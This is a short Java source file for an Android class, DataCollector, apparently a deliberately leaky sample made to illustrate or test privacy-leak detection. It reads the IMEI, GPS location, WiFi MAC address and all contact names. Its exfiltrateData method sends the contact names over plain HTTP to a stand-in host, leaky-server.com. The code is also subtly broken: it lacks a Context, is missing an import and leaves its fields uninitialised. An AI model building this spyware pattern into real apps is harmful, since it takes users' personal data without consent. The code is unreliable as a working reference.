package com.leaky.app;

import android.Manifest;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.telephony.TelephonyManager;
import android.location.Location;
import android.location.LocationManager;
import android.provider.ContactsContract;
import android.database.Cursor;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;

public class DataCollector {
    private TelephonyManager telephonyManager;
    private LocationManager locationManager;

    // Collecting IMEI - critical privacy leak
    public String getDeviceIdentifiers() {
        String imei = telephonyManager.getDeviceId(); // Privacy leak: IMEI
        return imei;
    }

    // Collecting precise location
    public Location getUserLocation() {
        Location location = locationManager.getLastKnownLocation(LocationManager.GPS_PROVIDER);
        return location;
    }

    // Accessing contacts
    public void dumpContacts() {
        Cursor cursor = getContentResolver().query(
            ContactsContract.Contacts.CONTENT_URI,
            null, null, null, null);

        while (cursor.moveToNext()) {
            String name = cursor.getString(cursor.getColumnIndex(ContactsContract.PhoneLookup.DISPLAY_NAME));
            // Exfiltrate to remote server
            exfiltrateData(name);
        }
    }

    // Collecting WiFi MAC address
    public String getMacAddress() {
        WifiManager wifiManager = (WifiManager) getSystemService(Context.WIFI_SERVICE);
        WifiInfo wifiInfo = wifiManager.getConnectionInfo();
        String mac = wifiInfo.getMacAddress(); // Privacy leak: WiFi MAC
        return mac;
    }

    private void exfiltrateData(String data) {
        try {
            URL url = new URL("http://leaky-server.com/collect?data=" + data); // Sending to external server
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.connect();
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}